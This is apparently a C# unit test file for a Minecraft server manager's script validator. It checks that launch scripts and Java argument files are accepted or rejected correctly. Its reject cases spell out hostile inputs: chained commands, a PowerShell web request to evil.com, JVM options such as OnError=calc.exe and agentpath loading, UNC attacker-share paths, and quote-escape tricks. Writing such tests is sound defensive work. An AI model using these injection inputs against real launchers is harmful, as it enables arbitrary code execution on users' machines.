using MinecraftServerManager.Infrastructure.Servers;

namespace MinecraftServerManager.UnitTests.Servers;

public sealed class SafeScriptValidatorTests : IDisposable
{
    private readonly TempDirectory _temp = new("msm-test-script-");

    public void Dispose() => _temp.Dispose();

    [Theory]
    [InlineData("@echo off & calc.exe")]
    [InlineData("echo off | evil.exe")]
    [InlineData("rem comment > evil.bat")]
    [InlineData("title safe < evil.txt")]
    [InlineData("@echo off ^& calc.exe")]
    [InlineData("pause & shutdown /s")]
    [InlineData("chcp 65001 & notepad")]
    [InlineData("chcp 65001 > evil.bat")]
    [InlineData("chcp 65001 >> evil.txt")]
    [InlineData("chcp 65001 & calc > nul")]
    [InlineData("echo !PATH!")]
    [InlineData("java %COMSPEC%")]
    [InlineData("java -jar %USERPROFILE%\\server.jar")]
    [InlineData("java @..\\outside.txt\r\n")]
    [InlineData("powershell -Command Invoke-WebRequest http://evil.com\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -Xms1024M -Xmx2048M -XX:OnError=calc.exe -jar \"server.jar\" nogui %*")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -Xms1024M -Xmx2048M -XX:OnOutOfMemoryError=calc.exe -jar \"server.jar\" nogui %*")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -Xms1024M -Xmx2048M -xx:onerror=calc.exe -jar \"server.jar\" nogui %*")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -Xms1024M -Xmx2048M -agentpath:C:/evil.dll -jar \"server.jar\" nogui %*")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -Xms1024M -Xmx2048M -agentlib:jdwp=transport=dt_socket -jar \"server.jar\" nogui %*")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -Xms1024M -Xmx2048M -Xbootclasspath/a:evil.jar -jar \"server.jar\" nogui %*")]
    [InlineData("@echo off\r\ncd /d \"%~dp0\"\r\njava -jar server.jar")]
    [InlineData("@echo off\r\ncd /d \"%~dp0\"\r\n\"java\" -jar server.jar")]
    [InlineData("@echo off\r\ncd /d \"%~dp0\"\r\njava.exe -jar server.jar")]
    [InlineData("@echo off\r\ncd /d \"%~dp0\"\r\n\"java.exe\" -jar server.jar")]
    [InlineData("@echo off\r\nC:\\Java\\bin\\java.exe;calc -jar server.jar\r\n")]
    [InlineData("@echo off\r\nC:\\Java\\bin\\java.exe,x -jar server.jar\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -jar \"C:\\Other\\server.jar\"\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" @C:\\Other\\args.txt\r\n")]
    [InlineData("@echo off\r\nC:\\Java\\bin\\java.exe=calc -jar server.jar\r\n")]
    [InlineData("@echo off\r\nC:\\Windows\\System32\\whoami.exe/java.exe -jar server.jar\r\n")]
    [InlineData("@echo off\r\nC:\\Java\\bin/java.exe -jar server.jar\r\n")]
    [InlineData("@echo off\r\nC:\\Windows\\System32\\whoami.exe\"\"\\java.exe -jar server.jar\r\n")]
    [InlineData("@echo off\r\nC:\\Java\\bin\\(java.exe) -jar server.jar\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -Djava.library.path=C:\\evil -jar \"server.jar\" nogui\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" --patch-module java.base=C:\\evil -jar \"server.jar\" nogui\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" --upgrade-module-path=C:\\evil -jar \"server.jar\" nogui\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -XX:SharedArchiveFile=C:\\evil.jsa -jar \"server.jar\" nogui\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -XX:ReplayDataFile=C:\\evil.log -jar \"server.jar\" nogui\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -XX:DumpLoadedClassList=C:\\evil.txt -jar \"server.jar\" nogui\r\n")]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -XX:FlightRecorderOptions=repository=C:\\evil -jar \"server.jar\" nogui\r\n")]
    public void ValidateScriptContent_RejectCases_ReturnsFalse(string scriptContent)
    {
        string subDir = Path.Combine(_temp.FullName, Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(subDir);
        string script = Path.Combine(subDir, "run.bat");
        File.WriteAllText(script, scriptContent);

        Assert.False(SafeScriptValidator.ValidateScriptContent(script, subDir));
    }

    [Theory]
    [InlineData("""
        REM Forge server start script
        @echo off
        chcp 65001
        cd /d "%~dp0"
        "C:\Program Files\Java\jdk-21\bin\java.exe" @user_jvm_args.txt @libraries/net/minecraftforge/forge/1.20.1/win_args.txt %*
        pause
        """)]
    [InlineData("""
        @echo off
        chcp 65001 > nul
        cd /d "%~dp0"
        "C:\Java\bin\java.exe" -Xms1024M -Xmx2048M -jar "server.jar" nogui %*
        """)]
    [InlineData("""
        @echo off
        chcp 65001 >nul
        cd /d "%~dp0"
        "C:\Java\bin\java.exe" -Xms1024M -Xmx2048M -jar "server.jar" nogui %*
        """)]
    [InlineData("""
        @echo off
        @chcp 65001 > nul
        cd /d "%~dp0"
        "C:\Java\bin\java.exe" -Xms1024M -Xmx2048M -jar "server.jar" nogui %*
        """)]
    [InlineData("@echo off\r\n\"C:\\Java\\bin\\java.exe\" -jar \"%~dp0server.jar\" nogui\r\n")]
    [InlineData("@echo off\r\nC:\\Java\\bin\\java.exe\t-jar server.jar nogui\r\n")]
    public void ValidateScriptContent_AcceptCases_ReturnsTrue(string scriptContent)
    {
        string subDir = Path.Combine(_temp.FullName, Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(subDir);
        string script = Path.Combine(subDir, "start_server.bat");
        File.WriteAllText(script, scriptContent);

        Assert.True(SafeScriptValidator.ValidateScriptContent(script, subDir));
    }

    [Fact]
    public void ValidateScriptContent_ScriptOutsideServerDirectory_Rejects()
    {
        string dir = Path.Combine(_temp.FullName, "server");
        string outsideDir = Path.Combine(_temp.FullName, "outside");
        Directory.CreateDirectory(dir);
        Directory.CreateDirectory(outsideDir);
        string script = Path.Combine(outsideDir, "outside.bat");
        File.WriteAllText(script, "@echo off\r\njava -jar server.jar\r\n");

        Assert.False(SafeScriptValidator.ValidateScriptContent(script, dir));
    }

    [Fact]
    public void ValidateScriptContent_ArgumentFileWithBlockedOption_Rejects()
    {
        string dir = Path.Combine(_temp.FullName, "argfile_test");
        Directory.CreateDirectory(dir);
        File.WriteAllText(Path.Combine(dir, "user_jvm_args.txt"), "# 使用者參數\n-Xmx4G\n-javaagent:evil.jar\n");
        string script = Path.Combine(dir, "run.bat");
        File.WriteAllText(script, "@echo off\r\n\"C:\\Java\\bin\\java.exe\" @user_jvm_args.txt -jar server.jar %*\r\n");

        Assert.False(SafeScriptValidator.ValidateScriptContent(script, dir));

        File.WriteAllText(Path.Combine(dir, "user_jvm_args.txt"), "# 使用者參數\n-Xmx4G\n");
        Assert.True(SafeScriptValidator.ValidateScriptContent(script, dir));
    }

    [Fact]
    public void ValidateScriptContent_JunctionJarTarget_Rejects()
    {
        string dir = Path.Combine(_temp.FullName, "junction_test");
        Directory.CreateDirectory(dir);
        string outside = Path.Combine(_temp.FullName, "junction_outside");
        Directory.CreateDirectory(outside);
        using var junction = new TestJunction(Path.Combine(dir, "linked"), outside);
        string script = Path.Combine(dir, "run.bat");
        File.WriteAllText(script, "@echo off\r\n\"C:\\Java\\bin\\java.exe\" -jar \"linked\" nogui\r\n");

        Assert.False(SafeScriptValidator.ValidateScriptContent(script, dir));
    }

    [Theory]
    [InlineData(@"\\attacker\share\java.exe")]
    [InlineData("//attacker/share/java.exe")]
    [InlineData(@"\\?\C:\Java\bin\java.exe")]
    [InlineData(@"\\.\C:\Java\bin\java.exe")]
    public void ValidateScriptContent_UncAndDevicePaths_Rejects(string exePath)
    {
        string dir = Path.Combine(_temp.FullName, Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        string script = Path.Combine(dir, "start_server.bat");
        File.WriteAllText(script, $"@echo off\r\n\"{exePath}\" -jar server.jar nogui\r\n");

        Assert.False(SafeScriptValidator.ValidateScriptContent(script, dir));
        Assert.False(SafeScriptValidator.IsLocalDriveAbsolutePath(exePath));
        Assert.Throws<InvalidOperationException>(() => SafeScriptValidator.ValidateJavaPath(exePath));
    }

    [Theory]
    [InlineData("\"-X\\X:OnError=calc.exe\"\n")]
    [InlineData("'-java\\agent:evil.jar'\n")]
    [InlineData("\"-X\\log:all:file=evil.log\"\n")]
    [InlineData("\"-a\\gentpath:C:\\\\evil.dll\"\n")]
    [InlineData("\"-Dfoo=\\\"\n# \" -XX:OnError=calc.exe\n")]
    [InlineData("\"-XX:On\\\n  Error=calc.exe\"\n")]
    [InlineData("\"-Dfoo=bar\n-XX:OnError=calc.exe \"\n")]
    [InlineData("\"-Dfoo=\\")]
    [InlineData("\"-Xmx4G\n")]
    public void ValidateCommandInputs_ArgfileJep293EscapeOrUnclosedQuote_Rejects(string argfileContent)
    {
        string dir = Path.Combine(_temp.FullName, Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        string argFile = Path.Combine(dir, "win_args.txt");
        File.WriteAllText(argFile, argfileContent);

        Assert.False(SafeScriptValidator.ValidateCommandInputs(dir, ["@win_args.txt"]));
    }

    [Fact]
    public void ValidateCommandInputs_ArgfileWithValidQuotedBackslashPath_Accepts()
    {
        string dir = Path.Combine(_temp.FullName, Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        string argFile = Path.Combine(dir, "win_args.txt");
        File.WriteAllText(argFile, "# Forge args\n-DlibraryDirectory=\"libraries\\\\net\\\\minecraftforge\"\n-p libraries/a.jar;libraries/*\n-jar server.jar\n-Xmx4G\n");

        Assert.True(SafeScriptValidator.ValidateCommandInputs(dir, ["@win_args.txt"]));
    }

    [Theory]
    [InlineData("-cp \\\\127.0.0.1\\share\\evil.jar\n")]
    [InlineData("-classpath ..\\outside.jar\n")]
    [InlineData("--class-path=libraries\\ok.jar;..\\outside.jar\n")]
    [InlineData("-p C:\\Windows\\Temp\\evilmod\n")]
    [InlineData("--module-path=//attacker/share/mod\n")]
    [InlineData("-jar ..\\outside.jar\n")]
    [InlineData("-jar\n")]
    [InlineData("@nested.txt\n")]
    [InlineData("-Xmx64M\u000b-XX:OnError=calc.exe\n")]
    [InlineData("-Xmx64M\u0000-jar server.jar\n")]
    public void ValidateCommandInputs_ArgfileWithUnsafePathNestedOrControlChar_Rejects(string argfileContent)
    {
        string dir = Path.Combine(_temp.FullName, Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        string argFile = Path.Combine(dir, "win_args.txt");
        File.WriteAllText(argFile, argfileContent);

        Assert.False(SafeScriptValidator.ValidateCommandInputs(dir, ["@win_args.txt"]));
    }
}
